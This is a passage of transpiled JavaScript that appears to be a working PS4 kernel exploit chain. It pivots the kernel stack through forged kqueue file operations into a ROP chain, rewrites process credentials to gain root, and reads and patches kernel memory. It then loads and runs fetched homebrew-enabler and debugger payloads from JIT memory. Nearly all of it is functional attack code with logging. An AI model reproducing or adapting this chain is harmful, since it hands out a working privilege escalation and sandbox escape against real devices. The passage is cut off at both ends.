    var opsOk = qword(0) === BigInt("0") && qword(8) === ret0 && qword(32) === touch;
    log("F-FAKEOPS", "addr=" + h16(b) + " isfd=" + h16(qword(0)) + " attach=" + h16(qword(8)) + " touch=" + h16(qword(32)) + " ok=" + opsOk);
    if (!opsOk) fin("F fakeOps readback");
    return {
      slot: slot,
      ops: ops,
      fakeOps: b,
      ret0: ret0,
      touch: touch
    };
  }
  function stage6Bridge(d, f, credential, guardScan, applyPatch) {
    var gStack = d.fake + BigInt("4096");
    var gCtx = d.fake + BigInt("5888");
    var gMark = d.fake + BigInt("5760");
    var gIdent = BigInt("0x31344b5052544f4f");
    var marker = BigInt("0x4d4d524f4f544a31");
    var uidBefore = credential ? scn("getuid") : null;
    var put64 = function put64(dv, off, value) {
      var v2 = BigInt(value);
      dv.setUint32(off, Number(v2 & BigInt("0xffffffff")), true);
      dv.setUint32(off + 4, Number(v2 >> BigInt("32") & BigInt("0xffffffff")), true);
    };
    var get64 = function get64(dv, off) {
      return BigInt(dv.getUint32(off, true)) | BigInt(dv.getUint32(off + 4, true)) << BigInt("32");
    };
    var event = allocBuf(64);
    var rootKq = scn("kqueue");
    if (rootKq < 3) fin("G root kqueue rc=" + rootKq);
    zeroBuf(event);
    put64(event.dv, 0, gIdent);
    event.dv.setInt16(8, -23, true);
    event.dv.setInt16(10, 1, true);
    var before = "kq=" + rootKq + " ident=" + h16(gIdent) + " slot=" + h16(f.slot) + " fakeOps=" + h16(f.fakeOps);
    if (ctx().markSync) ctx().markSync("G-ARM-BEFORE", before);else log("G-ARM-BEFORE", before);
    var armRc = scn("kevent", rootKq, event.addr, 1, 0, 0, 0);
    log("G-ARM-AFTER", "rc=" + armRc);
    if (armRc !== 0) fin("G initial EV_ADD -23 rc=" + armRc);
    var zero = allocBuf(96);
    zeroBuf(zero);
    var pin = allocBuf(40);
    zeroBuf(pin);
    pin.dv.setUint32(0, 1073741824, true);
    d.copyIn(d.fake + BigInt("56"), pin, 4);
    d.copyIn(d.fake + BigInt("80"), zero, 16);
    d.copyIn(d.fake + BigInt("2304"), zero, 96);
    d.copyIn(d.fake + BigInt("2560"), zero, 96);
    put64(pin.dv, 0, f.touch);
    d.copyIn(f.fakeOps + BigInt("32"), pin, 8);
    var opsCheck = allocBuf(40);
    d.copyOut(f.fakeOps, opsCheck, 40);
    if (get64(opsCheck.dv, 8) !== f.ret0 || get64(opsCheck.dv, 32) !== f.touch) fin("G fakeOps changed before restore");
    put64(pin.dv, 0, BigInt("0"));
    d.copyIn(gMark, pin, 8);
    var stackWords = [ka(P[23]), gCtx, ka(P[18])];
    if (credential) {
      stackWords.push(ka(P[24]), BigInt("0"), ka(P[21]), BigInt("0x100000000"), ka(P[22]), BigInt("0"), ka(P[30]), BigInt("0"));
      var credWrite = function credWrite(offset, value) {
        return stackWords.push(ka(P[24]), BigInt("0"), ka(P[25]), BigInt("0"), ka(P[22]), BigInt(offset), ka(P[27]), BigInt("0"), ka(P[22]), BigInt(value), ka(P[28]), BigInt("0"));
      };
      credWrite(88, BigInt("0x4801000000000013"));
      credWrite(96, -BigInt("1"));
      credWrite(104, -BigInt("1"));
    }
    if (!guardScan) stackWords.push(ka(P[21]), f.slot, ka(P[22]), f.ops, ka(P[28]), BigInt("0"));
    var kb1 = [ka(P[21]), marker, ka(P[23]), gMark, ka(P[29]), BigInt("0"), ka(P[21]), gCtx + BigInt("16"), ka(P[26]), BigInt("0"), ka(P[22]), -BigInt("120"), ka(P[27]), BigInt("0"), ka(P[23]), gCtx + BigInt("8"), ka(P[29]), BigInt("0"), ka(P[21]), ka(P[20]), ka(P[23]), gCtx + BigInt("56"), ka(P[29]), BigInt("0"), ka(P[23]), gCtx, ka(P[19])];
    stackWords.push.apply(stackWords, kb1);
    if (stackWords.length > 112) fin("G stack exceeds kgo cap");
    var stack = allocBuf(stackWords.length * 8);
    zeroBuf(stack);
    for (var i = 0; i < stackWords.length; i++) put64(stack.dv, i * 8, stackWords[i]);
    d.copyIn(gStack, stack, stack.ab.byteLength);
    log(guardScan ? "G-CRED-STACK" : "G-RESTORE-STACK", "words=" + stackWords.length + " credential=" + credential + " guardScan=" + guardScan + " at=" + h16(gStack) + " slot=" + h16(f.slot) + " ops=" + h16(f.ops));
    zeroBuf(event);
    put64(event.dv, 0, gIdent);
    event.dv.setInt16(8, -23, true);
    event.dv.setInt16(10, 1, true);
    put64(event.dv, 32, ka(P[17]));
    put64(event.dv, 40, gStack);
    var fire = "kq=" + rootKq + " nchanges=2 popRSP=" + h16(ka(P[17])) + " stack=" + h16(gStack);
    if (ctx().markSync) ctx().markSync(guardScan ? "G-CRED-BEFORE" : "G-RESTORE-BEFORE", fire);else log(guardScan ? "G-CRED-BEFORE" : "G-RESTORE-BEFORE", fire);
    var fireRc = scn("kevent", rootKq, event.addr, 2, 0, 0, 0);
    var markRead = allocBuf(8);
    d.copyOut(gMark, markRead, 8);
    var observed = get64(markRead.dv, 0);
    var restored = observed === marker;
    log(guardScan ? "G-CRED-AFTER" : "G-RESTORE-AFTER", "rc=" + fireRc + " marker=" + h16(observed) + " want=" + h16(marker) + " restored=" + restored);
    if (!restored) fin("G restore marker missing");
    var uidAfter = credential ? scn("getuid") : null;
    if (credential) log("H-UID", "before=" + uidBefore + " after=" + uidAfter + " marker=" + restored);
    var guards = null,
      patchResult = null;
    if (guardScan) {
      var gRes = d.fake + BigInt("5632");
      var resultBuf = allocBuf(8);
      var zeroQ = allocBuf(8);
      zeroBuf(zeroQ);
      var runRead = function runRead(address) {
        var words = [ka(P[23]), gCtx, ka(P[18]), ka(P[21]), address, ka(P[26]), BigInt("0"), ka(P[23]), gRes, ka(P[29]), BigInt("0")].concat(kb1);
        if (words.length > 112) throw new Error("kread stack cap");
        var buf = allocBuf(words.length * 8);
        zeroBuf(buf);
        for (var _i10 = 0; _i10 < words.length; _i10++) put64(buf.dv, _i10 * 8, words[_i10]);
        d.copyIn(gStack, buf, buf.ab.byteLength);
        d.copyIn(gRes, zeroQ, 8);
        d.copyIn(gMark, zeroQ, 8);
        var rc = scn("kevent", rootKq, event.addr, 2, 0, 0, 0);
        d.copyOut(gMark, resultBuf, 8);
        if (get64(resultBuf.dv, 0) !== marker) throw new Error("kread marker missing at " + h16(address) + " rc=" + rc);
        d.copyOut(gRes, resultBuf, 8);
        return get64(resultBuf.dv, 0);
      };
      var readBytes2 = function readBytes2(address, length) {
        var aligned = address & ~BigInt("7");
        var shift = Number((address & BigInt("7")) * BigInt("8"));
        var value = runRead(aligned) >> BigInt(shift);
        if (shift + length * 8 > 64) value |= runRead(aligned + BigInt("8")) << BigInt(64 - shift);
        return Number(value & (BigInt("1") << BigInt(length * 8)) - BigInt("1")) >>> 0;
      };
      var stock = 0,
        patched = 0,
        odd = 0,
        error = null;
      try {
        for (var _i11 = 0; _i11 < T.PG.length; _i11++) {
          var rva = T.PG[_i11];
          var got = readBytes2(ka(rva), T.PGL[_i11]);
          var wantStock = T.PGN[_i11] >>> 0;
          var wantPatched = T.PGW[_i11] >>> 0;
          var state = got === wantStock ? "stock" : got === wantPatched ? "patched" : "odd";
          if (state === "stock") stock++;else if (state === "patched") patched++;else odd++;
          log("I-GUARD", "i=" + _i11 + " rva=" + h16(rva) + " len=" + T.PGL[_i11] + " got=" + h16(got) + " stock=" + h16(wantStock) + " patched=" + h16(wantPatched) + " state=" + state);
        }
      } catch (e) {
        error = String(e);
        log("I-GUARD-ERROR", error);
      }
      guards = {
        stock: stock,
        patched: patched,
        odd: odd,
        error: error
      };
      log("I-GUARDS", "stock=" + stock + " patched=" + patched + " odd=" + odd + " total=" + T.PG.length + " error=" + (error || "none"));
      if (applyPatch) {
        patchResult = {
          attempted: false,
          applied: false,
          error: null
        };
        if (stock !== T.PG.length || patched !== 0 || odd !== 0 || error || uidAfter !== 0) {
          patchResult.error = "guard/UID gate stock=" + stock + " patched=" + patched + " odd=" + odd + " uid=" + uidAfter + " error=" + (error || "none");
          log("J-PATCH-SKIP", patchResult.error);
        } else {
          var swapped = false;
          var pointerBuf = allocBuf(8);
          var pointerCheck = allocBuf(8);
          try {
            if (T.PKB_BYTES !== 632 || T.PKB.length !== 1264) throw new Error("1400 blob size mismatch");
            var jfd = scn("jitshm_create", 0, 16384, 7);
            log("J-JITFD", "fd=" + jfd);
            if (jfd < 0) throw new Error("jitshm_create rc=" + jfd);
            var mmapAddr = function mmapAddr(hint, flags) {
              var m = scn64("mmap", hint, 16384, 7, flags, jfd, 0);
              return BigInt(m.hi >>> 0) << BigInt("32") | BigInt(m.lo >>> 0);
            };
            var execAddr = mmapAddr(BigInt("0x940900000"), 17);
            if (execAddr === BigInt("0xffffffffffffffff") || execAddr < BigInt("0x10000")) {
              execAddr = mmapAddr(BigInt("0"), 1);
              log("J-JIT-FLOAT", "addr=" + h16(execAddr));
            }
            if (execAddr === BigInt("0xffffffffffffffff") || execAddr < BigInt("0x10000")) throw new Error("jitshm mmap failed");
            var payload = allocBuf(632);
            var bytes = new Uint8Array(payload.ab);
            for (var _i12 = 0; _i12 < 632; _i12++) bytes[_i12] = parseInt(T.PKB.slice(_i12 * 2, _i12 * 2 + 2), 16);
            if (bytes[0] !== 185 || bytes[1] !== 130 || bytes[631] !== 195) throw new Error("1400 blob signature");
            d.copyIn(execAddr, payload, 632);
            var copyCheck = allocBuf(632);
            d.copyOut(execAddr, copyCheck, 632);
            var _got = new Uint8Array(copyCheck.ab);
            for (var _i13 = 0; _i13 < 632; _i13++) if (_got[_i13] !== bytes[_i13]) throw new Error("blob readback byte=" + _i13);
            log("J-BLOB", "addr=" + h16(execAddr) + " fd=" + jfd + " bytes=632 head=b982 tail=c3 verified=true");
            put64(pointerBuf.dv, 0, execAddr);
            d.copyIn(f.fakeOps + BigInt("32"), pointerBuf, 8);
            swapped = true;
            d.copyOut(f.fakeOps + BigInt("32"), pointerCheck, 8);
            if (get64(pointerCheck.dv, 0) !== execAddr) throw new Error("f_touch swap readback");
            zeroBuf(event);
            put64(event.dv, 0, gIdent);
            event.dv.setInt16(8, -23, true);
            event.dv.setInt16(10, 1, true);
            if (ctx().markSync) ctx().markSync("J-PATCH-BEFORE", "kq=" + rootKq + " exec=" + h16(execAddr) + " kbase=" + h16(STATE.kbase));
            patchResult.attempted = true;
            var patchRc = scn("kevent", rootKq, event.addr, 1, 0, 0, 0);
            log("J-PATCH-AFTER", "rc=" + patchRc);
          } catch (e) {
            patchResult.error = String(e);
            log("J-PATCH-ERROR", patchResult.error);
          }
          if (swapped) {
            try {
              put64(pointerBuf.dv, 0, f.touch);
              d.copyIn(f.fakeOps + BigInt("32"), pointerBuf, 8);
              d.copyOut(f.fakeOps + BigInt("32"), pointerCheck, 8);
              if (get64(pointerCheck.dv, 0) !== f.touch) throw new Error("f_touch restore readback");
              log("J-TOUCH-RESTORED", h16(f.touch));
            } catch (e) {
              fin("J f_touch restore failed: " + e);
            }
          }
          zeroBuf(event);
          put64(event.dv, 0, gIdent);
          event.dv.setInt16(8, -23, true);
          event.dv.setInt16(10, 1, true);
          put64(event.dv, 32, ka(P[17]));
          put64(event.dv, 40, gStack);
          if (patchResult.attempted && !patchResult.error) {
            try {
              var sysCall = runRead(ka(P[0]));
              var patchedFirstSix = 0;
              for (var _i14 = 0; _i14 < 6; _i14++) if (readBytes2(ka(T.PG[_i14]), T.PGL[_i14]) === T.PGW[_i14] >>> 0) patchedFirstSix++;
              var narg = readBytes2(ka(P[0] - 8), 4);
              patchResult.applied = sysCall === ka(P[1]) && patchedFirstSix === 6 && narg === 2;
              log("K-PATCH-CHECK", "syscall11=" + h16(sysCall) + " want=" + h16(ka(P[1])) + " first6=" + patchedFirstSix + " narg=" + narg + " applied=" + patchResult.applied);
              if (ctx().params.get("ps4debug") === "1") {
                var debugGuards = [[3881008, 6, "554889e5e857", "b801000000c3"], [3881120, 6, "554889e5488b", "b801000000c3"], [3881152, 6, "554889e5f647", "b801000000c3"], [7783728, 1, "55", "c3"], [2082817, 5, "e83a634400", "31c0909090"], [3132252, 6, "eb04ad070000", "909090909090"], [3568629, 1, "77", "eb"], [3569889, 5, "488b410844", "e97c020000"], [4687796, 2, "740b", "9090"], [4613644, 1, "03", "07"], [4613652, 1, "03", "07"], [3163582, 6, "0f8598000000", "909090909090"]];
                var readHex = function readHex(rva, length) {
                  var hex2 = "";
                  for (var at = 0; at < length; at += 4) {
                    var count = Math.min(4, length - at);
                    var value = readBytes2(ka(rva + at), count);
                    for (var _i15 = 0; _i15 < count; _i15++) hex2 += (value >>> _i15 * 8 & 255).toString(16).padStart(2, "0");
                  }
                  return hex2;
                };
                var mismatches = [];
                for (var _i16 = 0; _i16 < debugGuards.length; _i16++) {
                  var _debugGuards$_i = _slicedToArray(debugGuards[_i16], 4),
                    _rva = _debugGuards$_i[0],
                    length = _debugGuards$_i[1],
                    accepted = _debugGuards$_i[2],
                    replacement = _debugGuards$_i[3];
                  var _got2 = readHex(_rva, length);
                  var _state = _got2 === accepted ? "accepted" : _got2 === replacement ? "replacement" : "mismatch";
                  log("DBG-GUARD", "i=" + _i16 + " rva=" + h16(_rva) + " got=" + _got2 + " accepted=" + accepted + " replacement=" + replacement + " state=" + _state);
                  if (_state === "mismatch") mismatches.push(_i16);
                }
                patchResult.debugCompatible = mismatches.length === 0;
                log("DBG-GUARDS", "compatible=" + patchResult.debugCompatible + " mismatches=" + mismatches.join(",") + " total=" + debugGuards.length);
              }
            } catch (e) {
              patchResult.error = String(e);
              log("K-PATCH-ERROR", patchResult.error);
            }
          }
        }
      }
      var downWords = [ka(P[23]), gCtx, ka(P[18]), ka(P[21]), f.slot, ka(P[22]), f.ops, ka(P[28]), BigInt("0")].concat(kb1);
      var downBuf = allocBuf(downWords.length * 8);
      zeroBuf(downBuf);
      for (var _i17 = 0; _i17 < downWords.length; _i17++) put64(downBuf.dv, _i17 * 8, downWords[_i17]);
      d.copyIn(gStack, downBuf, downBuf.ab.byteLength);
      d.copyIn(gMark, zeroQ, 8);
      if (ctx().markSync) ctx().markSync("I-DOWN-BEFORE", "slot=" + h16(f.slot));
      var downRc = scn("kevent", rootKq, event.addr, 2, 0, 0, 0);
      d.copyOut(gMark, resultBuf, 8);
      var downMark = get64(resultBuf.dv, 0);
      log("I-DOWN-AFTER", "rc=" + downRc + " marker=" + h16(downMark) + " restored=" + (downMark === marker));
      if (downMark !== marker) fin("I slot restoration marker missing");
    }
    zeroBuf(event);
    put64(event.dv, 0, gIdent);
    event.dv.setInt16(8, -23, true);
    event.dv.setInt16(10, 2, true);
    var deleteRc = scn("kevent", rootKq, event.addr, 1, 0, 0, 0);
    var closeRc = scn("close", rootKq);
    log("G-DOWN", "delete=" + deleteRc + " kq_close=" + closeRc + " slot=" + h16(f.slot) + " ops=" + h16(f.ops));
    if (deleteRc !== 0 || closeRc !== 0) fin("G bridge teardown failed");
    return {
      slot: f.slot,
      ops: f.ops,
      marker: observed,
      uidBefore: uidBefore,
      uidAfter: uidAfter,
      guards: guards,
      patchResult: patchResult
    };
  }
  function stage10Payload(_x, _x2) {
    return _stage10Payload.apply(this, arguments);
  }
  function _stage10Payload() {
    _stage10Payload = _asyncToGenerator(_regenerator().m(function _callee1(c, d) {
      var uid, sandboxStub, sandbox, r, mprotectStub, trial, trialAddr, rv, err, blob, size, jfd, mapJit, entry, chunk, check, out, got, at, _at, n, i, _at2, _n3, _i64, _rv, uidAfter, deadline, waited, readStub, rxBase, threadEntry, expected, actual, signatureOk, handle, paths, auditPaths, foundBefore, launch, handleValue, started, _loop2, _i67, _arr;
      return _regenerator().w(function (_context10) {
        while (1) switch (_context10.n) {
          case 0:
            uid = scn("getuid");
            sandboxStub = c.stubAddr.get(585) || findStubRaw(585);
            sandbox = null;
            if (sandboxStub) {
              r = c.callAddr(toI642(sandboxStub), [0, 0, 0, 0, 0, 0]);
              sandbox = r.i32;
            }
            log("L-AUTHORITY", "getuid=" + uid + " is_in_sandbox=" + (sandbox === null ? "stub-missing" : sandbox));
            if (uid !== 0) fin("L uid was not retained after bridge cleanup");
            mprotectStub = c.stubAddr.get(74) || findStubRaw(74);
            trial = scn64("mmap", 0, 16384, 3, 4098, -1, 0);
            trialAddr = BigInt(trial.hi >>> 0) << BigInt("32") | BigInt(trial.lo >>> 0);
            if (trialAddr !== BigInt("0xffffffffffffffff") && trialAddr >= BigInt("0x10000")) {
              if (mprotectStub) {
                rv = c.callAddr(toI642(mprotectStub), [toI642(trialAddr), toI642(16384), toI642(7), 0, 0, 0]).i32;
                err = rv === -1 ? c.errno() : 0;
                log("L-MPROTECT", "rw_to_rwx=" + rv + " errno=" + err + " page=" + h16(trialAddr));
              } else {
                log("L-MPROTECT", "stub-missing");
              }
              scn("munmap", trialAddr, 16384);
            } else {
              log("L-MPROTECT", "anon mmap failed=" + h16(trialAddr));
            }
            _context10.n = 1;
            return c.fetchFile("hen.bin?v=b18.13");
          case 1:
            blob = _context10.v;
            c.keepAlive.push(blob);
            if (blob.length !== 297496 || blob[0] !== 233 || blob[1] !== 166 || blob[2] !== 22 || blob[3] !== 0 || blob[4] !== 0) fin("L payload signature/length=" + blob.length + "/" + blob[0]);
            log("L-HEN-SOURCE", "hen.bin sha256=39452f5e1c305ac9efcb4745eef7958b4db8c6d85299529f08700970b009ea4d");
            log("L-HEN-CONFIG", "skipped=native-goldhen-2.4b18.13");
            size = blob.length + 16383 & ~16383;
            jfd = scn("jitshm_create", 0, size, 7);
            log("L-HEN-JITFD", "fd=" + jfd + " span=" + size);
            if (jfd < 0) fin("L HEN jitshm_create failed");
            mapJit = function mapJit(hint, flags) {
              var m = scn64("mmap", hint, size, 7, flags, jfd, 0);
              return BigInt(m.hi >>> 0) << BigInt("32") | BigInt(m.lo >>> 0);
            };
            entry = mapJit(BigInt("0x950000000"), 17);
            if (entry === BigInt("0xffffffffffffffff") || entry < BigInt("0x10000")) {
              entry = mapJit(0, 1);
              log("L-HEN-JIT-FLOAT", "entry=" + h16(entry));
            }
            log("L-PAYLOAD-MAP", "entry=" + h16(entry) + " size=" + size + " bytes=" + blob.length + " fd=" + jfd);
            if (entry === BigInt("0xffffffffffffffff") || entry < BigInt("0x10000")) fin("L payload JITSHM map failed");
            chunk = allocBuf(8192);
            check = allocBuf(8192);
            out = new Uint8Array(chunk.ab), got = new Uint8Array(check.ab);
            out.fill(0);
            for (at = 0; at < size; at += 8192) d.copyIn(entry + BigInt(at), chunk, 8192);
            log("L-HEN-ZERO", "bytes=" + size);
            for (_at = 0; _at < blob.length; _at += 8192) {
              n = Math.min(8192, blob.length - _at);
              out.fill(0);
              out.set(blob.subarray(_at, _at + n));
              d.copyIn(entry + BigInt(_at), chunk, n);
              d.copyOut(entry + BigInt(_at), check, n);
              for (i = 0; i < n; i++) if (got[i] !== out[i]) fin("L payload copy mismatch at " + (_at + i));
            }
            log("L-PAYLOAD-COPY", "bytes=" + blob.length + " exact=true");
            for (_at2 = blob.length; _at2 < size; _at2 += 8192) {
              _n3 = Math.min(8192, size - _at2);
              d.copyOut(entry + BigInt(_at2), check, _n3);
              for (_i64 = 0; _i64 < _n3; _i64++) if (got[_i64] !== 0) fin("L HEN BSS nonzero at " + (_at2 + _i64));
            }
            log("L-HEN-BSS", "zero_from=" + blob.length + " span=" + size);
            if (!(c.params.get("goldhen") === "1")) {
              _context10.n = 7;
              break;
            }
            if (c.markSync) c.markSync("L-HEN-DIRECT-BEFORE", "entry=" + h16(entry) + " bytes=" + blob.length);
            _rv = c.callAddr(toI642(entry), [toI642(0), toI642(0), toI642(0), toI642(0), toI642(0), toI642(0)]);
            log("L-HEN-DIRECT-RETURN", "rc=" + _rv.i32 + " complete=" + (_rv.i32 === 0));
            uidAfter = scn("getuid");
            if (!(_rv.i32 === 0 || uidAfter === 0)) {
              _context10.n = 2;
              break;
            }
            log("L-HEN-DIRECT-AFTER", "getuid=" + uidAfter + " direct_rc=" + _rv.i32 + " wait_ms=0");
            return _context10.a(2, true);
          case 2:
            deadline = Date.now() + 800;
            waited = 0;
          case 3:
            if (!(Date.now() < deadline)) {
              _context10.n = 6;
              break;
            }
            _context10.n = 4;
            return new Promise(function (resolve) {
              return setTimeout(resolve, 100);
            });
          case 4:
            waited += 100;
            uidAfter = scn("getuid");
            if (!(uidAfter === 0)) {
              _context10.n = 5;
              break;
            }
            return _context10.a(3, 6);
          case 5:
            _context10.n = 3;
            break;
          case 6:
            log("L-HEN-DIRECT-AFTER", "getuid=" + uidAfter + " direct_rc=" + _rv.i32 + " wait_ms=" + waited);
            return _context10.a(2, uidAfter === 0);
          case 7:
            readStub = num(c.stubAddr.get(3));
            rxBase = readStub - BigInt("0x2c160");
            if ((rxBase & BigInt("0x3fff")) !== BigInt("0")) fin("L libkernel_web RX base from read stub is unaligned: " + h16(rxBase));
            threadEntry = rxBase + BigInt("0x15270");
            expected = [3850979413, 22448104, 8948992, 2239758848];
            actual = expected.map(function (_, i) {
              return c.p.read4(toI642(threadEntry + BigInt(i * 4))) >>> 0;
            });
            signatureOk = actual.every(function (v2, i) {
              return v2 === expected[i];
            });
            log("L-PTHREAD", "rxBase=" + h16(rxBase) + " readStub=" + h16(readStub) + " addr=" + h16(threadEntry) + " words=" + actual.map(h16).join(",") + " signature=" + signatureOk);
            if (!signatureOk) fin("L 14.00 pthread_create signature mismatch");
            handle = allocBuf(8);
            zeroBuf(handle);
            paths = ["/data/hen", "/data/hen/hen.ini", "/data/hen/version.txt", "/data/hen/plugin_loader.prx", "/user/temp/hen.installed"];
            auditPaths = function auditPaths(phase) {
              var found = 0;
              log("L-HEN-AUDIT-START", "phase=" + phase + " getuid=" + scn("getuid"));
              for (var _i65 = 0, _paths = paths; _i65 < _paths.length; _i65++) {
                var path = _paths[_i65];
                var pathBuf = allocBuf(path.length + 1);
                var bytes = new Uint8Array(pathBuf.ab);
                for (var _i66 = 0; _i66 < path.length; _i66++) bytes[_i66] = path.charCodeAt(_i66);
                bytes[path.length] = 0;
                var fd = scn("open", pathBuf.addr, 0, 0);
                var _err = fd < 0 ? c.errno() : 0;
                log("L-HEN-OPEN", "phase=" + phase + " path=" + path + " fd=" + fd + " errno=" + _err);
                if (fd >= 0) {
                  found++;
                  log("L-HEN-CLOSE", "phase=" + phase + " path=" + path + " rc=" + scn("close", fd));
                }
              }
              log("L-HEN-AUDIT-END", "phase=" + phase + " found=" + found + "/" + paths.length);
              return found;
            };
            foundBefore = auditPaths("before");
            if (c.markSync) c.markSync("L-PAYLOAD-BEFORE", "entry=" + h16(entry) + " pthread=" + h16(threadEntry) + " bytes=" + blob.length + " args=handle,0,entry,0,0,0");
            launch = c.callAddr(toI642(threadEntry), [toI642(handle.addr), toI642(0), toI642(entry), toI642(0), toI642(0), toI642(0)]);
            handleValue = BigInt(handle.dv.getUint32(0, true)) | BigInt(handle.dv.getUint32(4, true)) << BigInt("32");
            started = launch.i32 === 0 && handleValue !== BigInt("0");
            log("L-PAYLOAD-AFTER", "pthread_create=" + launch.i32 + " handle=" + h16(handleValue) + " started=" + started);
            if (!started) {
              _context10.n = 10;
              break;
            }
            _loop2 = _regenerator().m(function _loop2() {
              var delay, phase, found;
              return _regenerator().w(function (_context1) {
                while (1) switch (_context1.n) {
                  case 0:
                    delay = _arr[_i67];
                    _context1.n = 1;
                    return new Promise(function (resolve) {
                      return setTimeout(resolve, delay);
                    });
                  case 1:
                    phase = delay === 3e3 ? "after-3s" : "after-10s";
                    found = auditPaths(phase);
                    log("L-HEN-AUDIT-DELTA", "phase=" + phase + " before=" + foundBefore + " after=" + found);
                  case 2:
                    return _context1.a(2);
                }
              }, _loop2);
            });
            _i67 = 0, _arr = [3e3, 7e3];
          case 8:
            if (!(_i67 < _arr.length)) {
              _context10.n = 10;
              break;
            }
            return _context10.d(_regeneratorValues(_loop2()), 9);
          case 9:
            _i67++;
            _context10.n = 8;
            break;
          case 10:
            return _context10.a(2, started);
        }
      }, _callee1);
    }));
    return _stage10Payload.apply(this, arguments);
  }
  function _runMini(_x3) {
    return _runMini2.apply(this, arguments);
  }
  function _runMini2() {
    _runMini2 = _asyncToGenerator(_regenerator().m(function _callee10(c) {
      var blob, statusOff, jfd, m, entry, o, word, k, _o12, readStub, rxBase, threadEntry, expected, actual, handle, rv, handleValue, attempt2, status, error;
      return _regenerator().w(function (_context11) {
        while (1) switch (_context11.n) {
          case 0:
            STATE.ctx = c;
            ensureStubs();
            _context11.n = 1;
            return c.fetchFile("mini_net.bin");
          case 1:
            blob = _context11.v;
            c.keepAlive.push(blob);
            statusOff = 213;
            if (blob.length !== 385 || blob[0] !== 83 || blob[statusOff] !== 239 || blob[statusOff + 1] !== 190 || blob[statusOff + 2] !== 173 || blob[statusOff + 3] !== 222) fin("MINI image signature/length mismatch");
            log("MINI-SOURCE", "bytes=" + blob.length + " sha256=1a408183ac8f8678b597c6296e6c952a23c05ae0991ddda3cbea1e0f39d93361");
            log("MINI-UID-PREMAP", "getuid=" + scn("getuid"));
            jfd = scn("jitshm_create", 0, 16384, 7);
            if (jfd < 0) fin("MINI jitshm_create rc=" + jfd + " errno=" + c.errno());
            m = scn64("mmap", 0, 16384, 7, 1, jfd, 0);
            entry = BigInt(m.hi >>> 0) << BigInt("32") | BigInt(m.lo >>> 0);
            log("MINI-MAP", "entry=" + h16(entry) + " fd=" + jfd);
            if (entry === BigInt("0xffffffffffffffff") || entry < BigInt("0x10000")) fin("MINI JIT map failed");
            for (o = 0; o < blob.length; o += 8) {
              word = BigInt("0");
              for (k = 0; k < 8; k++) word |= BigInt(blob[o + k] || 0) << BigInt(k * 8);
              c.p.write8(toI642(entry + BigInt(o)), toI642(word));
            }
            for (_o12 = 0; _o12 < blob.length; _o12++) if ((c.p.read1(toI642(entry + BigInt(_o12))) & 255) !== blob[_o12]) fin("MINI copy mismatch at " + _o12);
            log("MINI-COPY", "bytes=" + blob.length + " exact=true");
            log("MINI-STATUS-BEFORE", h16(c.p.read4(toI642(entry + BigInt(statusOff))) >>> 0));
            readStub = num(c.stubAddr.get(3));
            rxBase = readStub - BigInt("0x2c160");
            if ((rxBase & BigInt("0x3fff")) !== BigInt("0")) fin("MINI libkernel_web RX base unaligned");
            threadEntry = rxBase + BigInt("0x15270");
            expected = [3850979413, 22448104, 8948992, 2239758848];
            actual = expected.map(function (_, i) {
              return c.p.read4(toI642(threadEntry + BigInt(i * 4))) >>> 0;
            });
            if (!actual.every(function (v2, i) {
              return v2 === expected[i];
            })) fin("MINI pthread signature mismatch");
            handle = allocBuf(8);
            zeroBuf(handle);
            log("MINI-UID", "getuid=" + scn("getuid"));
            if (c.markSync) c.markSync("MINI-BEFORE", "entry=" + h16(entry) + " pthread=" + h16(threadEntry));
            rv = c.callAddr(toI642(threadEntry), [toI642(handle.addr), toI642(0), toI642(entry), toI642(0), toI642(0), toI642(0)]);
            handleValue = BigInt(handle.dv.getUint32(0, true)) | BigInt(handle.dv.getUint32(4, true)) << BigInt("32");
            log("MINI-THREAD", "rc=" + rv.i32 + " handle=" + h16(handleValue));
            if (!(rv.i32 !== 0 || handleValue === BigInt("0"))) {
              _context11.n = 2;
              break;
            }
            return _context11.a(2, false);
          case 2:
            attempt2 = 0;
          case 3:
            if (!(attempt2 < 16)) {
              _context11.n = 6;
              break;
            }
            _context11.n = 4;
            return new Promise(function (resolve) {
              return setTimeout(resolve, 500);
            });
          case 4:
            status = c.p.read4(toI642(entry + BigInt(statusOff))) >>> 0;
            error = c.p.read4(toI642(entry + BigInt(statusOff + 4))) >>> 0;
            log("MINI-STATUS", "attempt=" + attempt2 + " status=" + h16(status) + " syscall_return=" + h16(error));
            if (!(status === 1611464706 || (status & 4294901760) === 3134193664)) {
              _context11.n = 5;
              break;
            }
            return _context11.a(2, status === 1611464706);
          case 5:
            attempt2++;
            _context11.n = 3;
            break;
          case 6:
            return _context11.a(2, false);
        }
      }, _callee10);
    }));
    return _runMini2.apply(this, arguments);
  }
  function runPs4Debug(_x4, _x5) {
    return _runPs4Debug.apply(this, arguments);
  }
  function _runPs4Debug() {
    _runPs4Debug = _asyncToGenerator(_regenerator().m(function _callee11(c, d) {
      var blob, diagnostics, _loop3, _i68, _diagnostics, size, jfd, m, entry, chunk, check, out, got, at, _at3, n, i, rv;
      return _regenerator().w(function (_context13) {
        while (1) switch (_context13.n) {
          case 0:
            STATE.ctx = c;
            ensureStubs();
            if (scn("getuid") !== 0) fin("DBG getuid changed before launch");
            _context13.n = 1;
            return c.fetchFile("ps4debug_silver.bin");
          case 1:
            blob = _context13.v;
            c.keepAlive.push(blob);
            if (blob.length !== 3277904 || blob[0] !== 233 || blob[1] !== 11 || blob[2] !== 41 || blob[3] !== 0 || blob[4] !== 0) fin("DBG image signature/length mismatch");
            log("DBG-SOURCE", "bytes=" + blob.length + " sha256=cac8655d37794523f394825d5d71214ec6ffdc24d3cd65db1e0fbd64b36b793e");
            diagnostics = [[10420, "488d3da559000031c041ff16", 2], [10441, "488d3d0459000031c041ff16", 3], [10462, "488d3d1856000031c041ff16", 4]];
            _loop3 = _regenerator().m(function _loop3() {
              var _diagnostics$_i, offset, expectedHex, stage, expectedBytes;
              return _regenerator().w(function (_context12) {
                while (1) switch (_context12.n) {
                  case 0:
                    _diagnostics$_i = _slicedToArray(_diagnostics[_i68], 3), offset = _diagnostics$_i[0], expectedHex = _diagnostics$_i[1], stage = _diagnostics$_i[2];
                    expectedBytes = expectedHex.match(/../g).map(function (x) {
                      return parseInt(x, 16);
                    });
                    if (expectedBytes.some(function (value, i) {
                      return blob[offset + i] !== value;
                    })) fin("DBG diagnostic image mismatch at " + h16(offset));
                    blob[offset] = 187;
                    blob[offset + 1] = stage;
                    blob.fill(0, offset + 2, offset + 5);
                    blob.fill(144, offset + 5, offset + 12);
